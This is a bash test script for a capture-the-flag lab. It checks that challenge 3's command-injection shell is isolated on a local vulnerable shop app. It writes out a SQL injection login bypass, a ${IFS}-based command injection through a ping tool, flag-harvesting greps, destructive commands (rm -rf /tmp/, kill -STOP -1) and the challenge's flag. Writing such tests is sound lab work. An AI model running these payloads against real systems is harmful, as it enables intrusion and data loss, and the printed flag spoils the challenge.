#!/usr/bin/env bash
# Checks on the running stack that the shell of challenge 3 gives the flag of challenge 3 and no other,
# and that it cannot break the shop or the tool itself. Run from the repository root, as CI does:
#   docker compose -f docker-compose.yml -f docker-compose.local.yml up -d --build
#   bash test/isolation.sh [base_url]
set -euo pipefail

URL=${1:-http://localhost:3000}
J=$(mktemp); trap 'rm -f "$J"' EXIT
pass=0
ok() { echo "PASS $1"; pass=$((pass + 1)); }
fail() { echo "FAIL $1"; exit 1; }

curl -s -o /dev/null -c "$J" --data-urlencode "username=admin' --" -d 'password=x&next=/' "$URL/login"
# run <command>: runs it through the injection (${IFS} instead of spaces) and prints the result page.
run() { curl -s -m 20 -b "$J" --data-urlencode "host=1|${1// /'${IFS}'}" "$URL/admin/tools/ping"; }

run 'id' | grep -q 'uid=' && ok "the injection gives a shell" || fail "no shell"
# Every readable file and the environment of every process. "flag" and "cat" are on the blacklist.
found=$(run 'grep -rhaoE CMCTF.[a-zA-Z0-9_]+ /app /tmp /home /opt /proc/1/environ' | grep -oE 'CMCTF.[a-zA-Z0-9_]+' | sort -u)
[ "$found" = 'CMCTF{p1p3s_4nd_1fs_b34t_bl4ckl1sts' ] && ok "only the flag of challenge 3 is readable" || fail "readable flags: $found"
run 'find / -name campusmart.*db' | grep -q 'campusmart\.db' && fail "the database is readable" || ok "no database next to the shell"

run 'rm -rf /tmp/' >/dev/null
run 'head /tmp/fl*' | grep -q 'CMCTF{p1p3s' && ok "the flag file comes back after a deletion" || fail "flag file gone"

run 'kill -STOP -1' >/dev/null || true
[ "$(curl -s -o /dev/null -m 5 -w '%{http_code}' "$URL/")" = 200 ] && ok "the shop runs while the tool is frozen" || fail "shop down"
for _ in $(seq 1 45); do
  if run 'head /tmp/fl*' | grep -q 'CMCTF{p1p3s'; then back=1; break; fi
  sleep 2
done
[ "${back:-}" = 1 ] && ok "a frozen tool restarts by itself" || fail "the tool did not come back"

echo "$pass checks passed"
